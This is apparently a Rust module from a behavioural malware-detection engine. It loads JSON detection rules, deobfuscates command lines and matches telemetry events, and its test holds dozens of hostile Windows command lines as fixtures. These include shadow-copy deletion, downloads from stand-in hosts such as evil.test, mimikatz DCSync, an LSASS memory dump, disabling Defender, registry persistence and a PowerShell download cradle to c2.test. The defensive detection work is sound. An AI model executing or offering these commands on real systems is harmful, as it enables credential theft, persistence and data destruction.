#![forbid(unsafe_code)]

use crate::{BehavioralFinding, Severity};
use kinedex_protocol::{EventKind, TelemetryEvent};
use serde::{Deserialize, Serialize};
use std::collections::BTreeMap;
use std::path::Path;

const EMBEDDED_DEFAULT_RULES: &str = include_str!("../../../rules/default_rules.json");

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct MatchGroup {
    #[serde(default)]
    pub all: Vec<String>,
    #[serde(default)]
    pub any: Vec<String>,
}

impl MatchGroup {
    fn matches(&self, lower_detail: &str) -> bool {
        let all_ok = self.all.iter().all(|needle| lower_detail.contains(needle));
        let any_ok =
            self.any.is_empty() || self.any.iter().any(|needle| lower_detail.contains(needle));
        all_ok && any_ok
    }
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct RuleDefinition {
    pub id: String,
    pub title: String,
    pub mitre_technique: String,
    pub severity: Severity,
    pub event_kinds: Vec<EventKind>,
    #[serde(default)]
    pub match_groups: Vec<MatchGroup>,
}

impl RuleDefinition {
    fn matches_event(&self, ev: &TelemetryEvent, lower_detail: &str) -> bool {
        if !self.event_kinds.contains(&ev.kind) {
            return false;
        }
        if self.match_groups.is_empty() {
            return true;
        }
        self.match_groups
            .iter()
            .any(|group| group.matches(lower_detail))
    }
}

/// Load embedded default rules plus any external `*.json` rule packs from `extra_dir`.
pub fn load_rules(extra_dir: Option<&Path>) -> Vec<RuleDefinition> {
    let mut by_id: BTreeMap<String, RuleDefinition> = BTreeMap::new();
    if let Ok(defaults) = serde_json::from_str::<Vec<RuleDefinition>>(EMBEDDED_DEFAULT_RULES) {
        for rule in defaults {
            by_id.insert(rule.id.clone(), rule);
        }
    }

    if let Some(dir) = extra_dir
        && let Ok(entries) = std::fs::read_dir(dir)
    {
        for entry in entries.flatten() {
            let path = entry.path();
            if path.extension().and_then(|e| e.to_str()) == Some("json")
                && let Ok(raw) = std::fs::read_to_string(&path)
                && let Ok(parsed) = serde_json::from_str::<Vec<RuleDefinition>>(&raw)
            {
                for rule in parsed {
                    by_id.insert(rule.id.clone(), rule);
                }
            }
        }
    }

    by_id.into_values().collect()
}

/// Strip evasive CMD caret (`^`), PowerShell backtick (`` ` ``), and inline empty-quote (`""`) obfuscation.
pub fn deobfuscate_command_line(raw: &str) -> Option<String> {
    if !raw.contains('^') && !raw.contains('`') && !raw.contains("\"\"") && !raw.contains("''") {
        return None;
    }

    let chars: Vec<char> = raw.chars().collect();
    let mut pass1 = String::with_capacity(raw.len());
    let mut i = 0usize;
    while i < chars.len() {
        let ch = chars[i];
        if (ch == '^' || ch == '`') && i + 1 < chars.len() {
            let next = chars[i + 1];
            if next == ch {
                pass1.push(ch);
                i += 2;
                continue;
            }
            // Strip single escape caret/backtick in evasive command lines.
            i += 1;
            continue;
        }
        pass1.push(ch);
        i += 1;
    }

    // Collapse inline empty quote splits inside tokens (e.g. `p""o""w""ershell`).
    let p_chars: Vec<char> = pass1.chars().collect();
    let mut out = String::with_capacity(pass1.len());
    let mut j = 0usize;
    while j < p_chars.len() {
        if j + 1 < p_chars.len()
            && ((p_chars[j] == '"' && p_chars[j + 1] == '"')
                || (p_chars[j] == '\'' && p_chars[j + 1] == '\''))
        {
            let prev_alnum = j > 0 && p_chars[j - 1].is_ascii_alphanumeric();
            let next_alnum = j + 2 < p_chars.len() && p_chars[j + 2].is_ascii_alphanumeric();
            if prev_alnum && next_alnum {
                j += 2;
                continue;
            }
        }
        out.push(p_chars[j]);
        j += 1;
    }

    let trimmed = out.trim();
    if trimmed == raw.trim() {
        None
    } else {
        Some(out)
    }
}

struct PreppedEvent<'a> {
    event: &'a TelemetryEvent,
    lower: String,
    deobf: Option<(String, String)>,
}

pub fn evaluate_dynamic_rules(
    rules: &[RuleDefinition],
    events: &[TelemetryEvent],
) -> Vec<BehavioralFinding> {
    let prepped: Vec<PreppedEvent<'_>> = events
        .iter()
        .map(|event| {
            let lower = event.detail.to_ascii_lowercase();
            let deobf = if event.kind == EventKind::ProcessStart {
                deobfuscate_command_line(&event.detail).map(|norm| {
                    let norm_lower = norm.to_ascii_lowercase();
                    (norm, norm_lower)
                })
            } else {
                None
            };
            PreppedEvent {
                event,
                lower,
                deobf,
            }
        })
        .collect();

    let mut findings = Vec::new();
    for rule in rules {
        let mut evidence = Vec::new();
        for item_prep in &prepped {
            let raw_hit = rule.matches_event(item_prep.event, &item_prep.lower);
            let norm_hit = !raw_hit
                && item_prep
                    .deobf
                    .as_ref()
                    .is_some_and(|(_, norm_lower)| rule.matches_event(item_prep.event, norm_lower));
            if raw_hit || norm_hit {
                let item = match item_prep.event.kind {
                    EventKind::DnsQuery => format!("DNS: {}", item_prep.event.detail),
                    EventKind::NetworkConnection => format!("NET: {}", item_prep.event.detail),
                    _ if norm_hit => {
                        let norm = item_prep
                            .deobf
                            .as_ref()
                            .map(|(s, _)| s.as_str())
                            .unwrap_or("");
                        format!("{} [deobf: {norm}]", item_prep.event.detail)
                    }
                    _ => item_prep.event.detail.clone(),
                };
                evidence.push(item);
            }
        }
        if !evidence.is_empty() {
            findings.push(BehavioralFinding {
                rule_id: rule.id.clone(),
                title: rule.title.clone(),
                mitre_technique: rule.mitre_technique.clone(),
                severity: rule.severity,
                evidence,
            });
        }
    }
    findings
}

#[cfg(test)]
mod tests {
    use super::*;
    use kinedex_protocol::TelemetrySource;

    #[test]
    fn embedded_rules_parse_and_detect_ransomware_lolbins() {
        let rules = load_rules(None);
        assert!(rules.len() >= 78);
        let unique_ids: std::collections::BTreeSet<&str> =
            rules.iter().map(|r| r.id.as_str()).collect();
        assert_eq!(unique_ids.len(), rules.len());

        let events = vec![
            TelemetryEvent::new_now(
                EventKind::ProcessStart,
                "vssadmin.exe delete shadows /all /quiet",
                TelemetrySource::GuestAgent,
            ),
            TelemetryEvent::new_now(
                EventKind::ProcessStart,
                "certutil.exe -urlcache -split -f http://evil.test/a.exe a.exe",
                TelemetrySource::GuestAgent,
            ),
            TelemetryEvent::new_now(
                EventKind::ProcessStart,
                "schtasks /create /tn Updater /tr C:\\temp\\a.exe /sc onlogon",
                TelemetrySource::GuestAgent,
            ),
            TelemetryEvent::new_now(
                EventKind::ProcessStart,
                "powershell.exe Set-MpPreference -DisableRealtimeMonitoring $true",
                TelemetrySource::GuestAgent,
            ),
            TelemetryEvent::new_now(
                EventKind::RegistryWrite,
                r"HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon\Userinit = C:\Temp\evil.exe",
                TelemetrySource::GuestAgent,
            ),
            TelemetryEvent::new_now(
                EventKind::RegistryWrite,
                r"HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\sethc.exe\Debugger = cmd.exe",
                TelemetrySource::GuestAgent,
            ),
            TelemetryEvent::new_now(
                EventKind::ProcessStart,
                "taskkill /f /im vssvc.exe",
                TelemetrySource::GuestAgent,
            ),
            TelemetryEvent::new_now(
                EventKind::RegistryWrite,
                r"HKLM\SOFTWARE\Microsoft\Active Setup\Installed Components\{1111}\StubPath = C:\Temp\evil.exe",
                TelemetrySource::GuestAgent,
            ),
            TelemetryEvent::new_now(
                EventKind::RegistryWrite,
                r"HKLM\SYSTEM\CurrentControlSet\Services\EvilSvc\ImagePath = C:\Temp\svc.exe",
                TelemetrySource::GuestAgent,
            ),
            TelemetryEvent::new_now(
                EventKind::NetworkConnection,
                "http GET evil.invalid/stage [ua=python-requests/2.31] (127.0.0.1:90)",
                TelemetrySource::HostNetworkSink,
            ),
            TelemetryEvent::new_now(
                EventKind::ProcessStart,
                r"sc create evilDrv type= kernel binPath= C:\Temp\evil.sys",
                TelemetrySource::GuestAgent,
            ),
            TelemetryEvent::new_now(
                EventKind::RegistryWrite,
                r"HKCU\Software\Classes\ms-settings\Shell\Open\command\default = cmd.exe",
                TelemetrySource::GuestAgent,
            ),
            TelemetryEvent::new_now(
                EventKind::ProcessStart,
                "powershell.exe -Command Get-Clipboard",
                TelemetrySource::GuestAgent,
            ),
            TelemetryEvent::new_now(
                EventKind::ProcessStart,
                "certutil.exe -addstore Root fake-ca.cer",
                TelemetrySource::GuestAgent,
            ),
            TelemetryEvent::new_now(
                EventKind::ProcessStart,
                "vaultcmd.exe /listcreds:\"Windows Credentials\"",
                TelemetrySource::GuestAgent,
            ),
            TelemetryEvent::new_now(
                EventKind::ProcessStart,
                "chisel.exe client 198.51.100.10:8080 R:socks",
                TelemetrySource::GuestAgent,
            ),
            TelemetryEvent::new_now(
                EventKind::ProcessStart,
                "msiexec.exe /q /i https://evil.test/payload.msi",
                TelemetrySource::GuestAgent,
            ),
            TelemetryEvent::new_now(
                EventKind::RegistryWrite,
                r"HKLM\SYSTEM\CurrentControlSet\Control\Lsa\Security Packages = kerberos, msv1_0, evilssp",
                TelemetrySource::GuestAgent,
            ),
            TelemetryEvent::new_now(
                EventKind::ProcessStart,
                "mimikatz.exe lsadump::dcsync /user:krbtgt",
                TelemetrySource::GuestAgent,
            ),
            TelemetryEvent::new_now(
                EventKind::ProcessStart,
                "powershell.exe -Command $g.CopyFromScreen(0,0,100,100)",
                TelemetrySource::GuestAgent,
            ),
            TelemetryEvent::new_now(
                EventKind::ProcessStart,
                "powershell.exe Add-MpPreference -ExclusionPath C:\\Users\\Public",
                TelemetrySource::GuestAgent,
            ),
            TelemetryEvent::new_now(
                EventKind::RegistryWrite,
                r"HKCU\Software\Classes\CLSID\{11111111-1111-1111-1111-111111111111}\InprocServer32\(default) = C:\Temp\evilcom.dll",
                TelemetrySource::GuestAgent,
            ),
            TelemetryEvent::new_now(
                EventKind::ProcessStart,
                r"C:\Windows\Microsoft.NET\Framework64\v4.0.30319\MSBuild.exe C:\Temp\inline.csproj",
                TelemetrySource::GuestAgent,
            ),
            TelemetryEvent::new_now(
                EventKind::ProcessStart,
                r"forfiles.exe /p c:\windows\system32 /m notepad.exe /c calc.exe",
                TelemetrySource::GuestAgent,
            ),
            TelemetryEvent::new_now(
                EventKind::ProcessStart,
                "fsutil usn deletejournal /d c:",
                TelemetrySource::GuestAgent,
            ),
            TelemetryEvent::new_now(
                EventKind::ProcessStart,
                "wmic /node:10.0.0.5 process call create cmd.exe",
                TelemetrySource::GuestAgent,
            ),
            TelemetryEvent::new_now(
                EventKind::FileWrite,
                r"C:\Users\Analyst\Documents\WindowsPowerShell\Microsoft.PowerShell_profile.ps1",
                TelemetrySource::GuestAgent,
            ),
            TelemetryEvent::new_now(
                EventKind::ProcessStart,
                r#"v^s^s^a^d^m^i^n.exe de^lete sh^adows /a""l""l /quiet"#,
                TelemetrySource::GuestAgent,
            ),
            TelemetryEvent::new_now(
                EventKind::ProcessStart,
                "wmic process call create cmd.exe",
                TelemetrySource::GuestAgent,
            ),
            TelemetryEvent::new_now(
                EventKind::ProcessStart,
                "bitsadmin /transfer job http://evil.test/s.exe C:\\Temp\\s.exe",
                TelemetrySource::GuestAgent,
            ),
            TelemetryEvent::new_now(
                EventKind::ProcessStart,
                "rundll32.exe C:\\Windows\\System32\\comsvcs.dll, MiniDump 640 C:\\Temp\\lsass.dmp full",
                TelemetrySource::GuestAgent,
            ),
            TelemetryEvent::new_now(
                EventKind::ProcessStart,
                "powershell Compress-Archive -Path C:\\Docs -DestinationPath C:\\Temp\\loot.zip",
                TelemetrySource::GuestAgent,
            ),
            TelemetryEvent::new_now(
                EventKind::NetworkConnection,
                "doh-query:c2.doh.test [type=1 ua=Dropper]",
                TelemetrySource::HostNetworkSink,
            ),
            TelemetryEvent::new_now(
                EventKind::RegistryWrite,
                r"HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\SilentProcessExit\notepad.exe\MonitorProcess = C:\Temp\evil.exe",
                TelemetrySource::GuestAgent,
            ),
            TelemetryEvent::new_now(
                EventKind::RegistryWrite,
                r"HKCU\Software\Microsoft\Command Processor\AutoRun = C:\Temp\stage.cmd",
                TelemetrySource::GuestAgent,
            ),
            TelemetryEvent::new_now(
                EventKind::ProcessStart,
                "amsi-scan: Invoke-Expression ([Convert]::FromBase64String('SQBFAFgA'))",
                TelemetrySource::GuestEtw,
            ),
            TelemetryEvent::new_now(
                EventKind::ProcessStart,
                r"image-load: C:\Users\Public\Temp\stage2.dll",
                TelemetrySource::GuestEtw,
            ),
            TelemetryEvent::new_now(
                EventKind::FileWrite,
                "ransomware-burst: 30 rapid file writes (ransom_indicators=6; samples=doc_00.locked)",
                TelemetrySource::GuestAgent,
            ),
            TelemetryEvent::new_now(
                EventKind::NetworkConnection,
                "http POST http://c2.test/exfil ; auth=Bearer; cookie=sid=1",
                TelemetrySource::HostNetworkSink,
            ),
            TelemetryEvent::new_now(
                EventKind::ProcessStart,
                "ps-scriptblock: Invoke-Expression (New-Object Net.WebClient).DownloadString('http://c2.test/p')",
                TelemetrySource::GuestEtw,
            ),
            TelemetryEvent::new_now(
                EventKind::FileWrite,
                r"named-pipe: \\.\pipe\kinedex_c2_pipe",
                TelemetrySource::GuestAgent,
            ),
            TelemetryEvent::new_now(
                EventKind::ProcessStart,
                r"process-stop: pid=777 C:\ProgramData\Microsoft\Windows Defender\Platform\MsMpEng.exe",
                TelemetrySource::GuestEtw,
            ),
            TelemetryEvent::new_now(
                EventKind::NetworkConnection,
                "port-sweep: 6 distinct network targets/channels probed (p1, p2, p3, p4, p5, p6)",
                TelemetrySource::HostNetworkSink,
            ),
            TelemetryEvent::new_now(
                EventKind::NetworkConnection,
                "dns-exfil: 616263.evil.test -> decoded='abc'",
                TelemetrySource::HostNetworkSink,
            ),
            TelemetryEvent::new_now(
                EventKind::ProcessStart,
                "ps-module: CommandInvocation(Invoke-WebRequest): http://c2.invalid/stage.ps1",
                TelemetrySource::GuestEtw,
            ),
            TelemetryEvent::new_now(
                EventKind::RegistryWrite,
                "service-create: EvilDropSvc",
                TelemetrySource::GuestAgent,
            ),
            TelemetryEvent::new_now(
                EventKind::NetworkConnection,
                "raw-ip-socket: 203.0.113.50:4444 pid=1234",
                TelemetrySource::GuestAgent,
            ),
            TelemetryEvent::new_now(
                EventKind::NetworkConnection,
                "ws-upgrade: ws.c2.invalid/channel (127.0.0.1:80)",
                TelemetrySource::HostNetworkSink,
            ),
            TelemetryEvent::new_now(
                EventKind::ProcessStart,
                "task-scheduler: id=106 \\UpdateTask | cmd.exe",
                TelemetrySource::GuestEtw,
            ),
            TelemetryEvent::new_now(
                EventKind::ProcessStart,
                "wmi-activity: id=5861 CommandLineEventConsumer=Persist",
                TelemetrySource::GuestEtw,
            ),
            TelemetryEvent::new_now(
                EventKind::NetworkConnection,
                "quic-initial:QUICv1 dcid=deadbeef (1200B) (127.0.0.1:443)",
                TelemetrySource::HostNetworkSink,
            ),
            TelemetryEvent::new_now(
                EventKind::ProcessStart,
                "dotnet-etw: id=154 InMemoryStage, Version=1.0.0.0",
                TelemetrySource::GuestEtw,
            ),
        ];

        let findings = evaluate_dynamic_rules(&rules, &events);
        let ids: Vec<&str> = findings.iter().map(|f| f.rule_id.as_str()).collect();
        assert!(ids.contains(&"KDX-DYN-004"));
        assert!(ids.contains(&"KDX-DYN-006"));
        assert!(ids.contains(&"KDX-DYN-012"));
        assert!(ids.contains(&"KDX-DYN-015"));
        assert!(ids.contains(&"KDX-DYN-020"));
        assert!(ids.contains(&"KDX-DYN-021"));
        assert!(ids.contains(&"KDX-DYN-030"));
        assert!(ids.contains(&"KDX-DYN-032"));
        assert!(ids.contains(&"KDX-DYN-036"));
        assert!(ids.contains(&"KDX-NET-005"));
        assert!(ids.contains(&"KDX-DYN-037"));
        assert!(ids.contains(&"KDX-DYN-038"));
        assert!(ids.contains(&"KDX-DYN-039"));
        assert!(ids.contains(&"KDX-DYN-040"));
        assert!(ids.contains(&"KDX-DYN-041"));
        assert!(ids.contains(&"KDX-DYN-042"));
        assert!(ids.contains(&"KDX-DYN-043"));
        assert!(ids.contains(&"KDX-DYN-044"));
        assert!(ids.contains(&"KDX-DYN-045"));
        assert!(ids.contains(&"KDX-DYN-046"));
        assert!(ids.contains(&"KDX-DYN-047"));
        assert!(ids.contains(&"KDX-DYN-048"));
        assert!(ids.contains(&"KDX-DYN-049"));
        assert!(ids.contains(&"KDX-DYN-050"));
        assert!(ids.contains(&"KDX-DYN-051"));
        assert!(ids.contains(&"KDX-DYN-052"));
        assert!(ids.contains(&"KDX-DYN-053"));
        assert!(ids.contains(&"KDX-DYN-054"));
        assert!(ids.contains(&"KDX-DYN-055"));
        assert!(ids.contains(&"KDX-DYN-056"));
        assert!(ids.contains(&"KDX-DYN-057"));
        assert!(ids.contains(&"KDX-NET-007"));
        assert!(ids.contains(&"KDX-DYN-058"));
        assert!(ids.contains(&"KDX-DYN-059"));
        assert!(ids.contains(&"KDX-DYN-060"));
        assert!(ids.contains(&"KDX-DYN-061"));
        assert!(ids.contains(&"KDX-DYN-065"));
        assert!(ids.contains(&"KDX-NET-008"));
        assert!(ids.contains(&"KDX-DYN-066"));
        assert!(ids.contains(&"KDX-DYN-067"));
        assert!(ids.contains(&"KDX-DYN-068"));
        assert!(ids.contains(&"KDX-NET-009"));
        assert!(ids.contains(&"KDX-NET-010"));
        assert!(ids.contains(&"KDX-DYN-070"));
        assert!(ids.contains(&"KDX-DYN-071"));
        assert!(ids.contains(&"KDX-DYN-072"));
        assert!(ids.contains(&"KDX-NET-011"));
        assert!(ids.contains(&"KDX-DYN-073"));
        assert!(ids.contains(&"KDX-DYN-074"));
        assert!(ids.contains(&"KDX-NET-012"));
        assert!(ids.contains(&"KDX-DYN-078"));
        let vss = findings
            .iter()
            .find(|f| f.rule_id == "KDX-DYN-004")
            .unwrap();
        assert!(
            vss.evidence
                .iter()
                .any(|e| e.contains("[deobf: vssadmin.exe delete shadows /all /quiet]"))
        );
    }
}
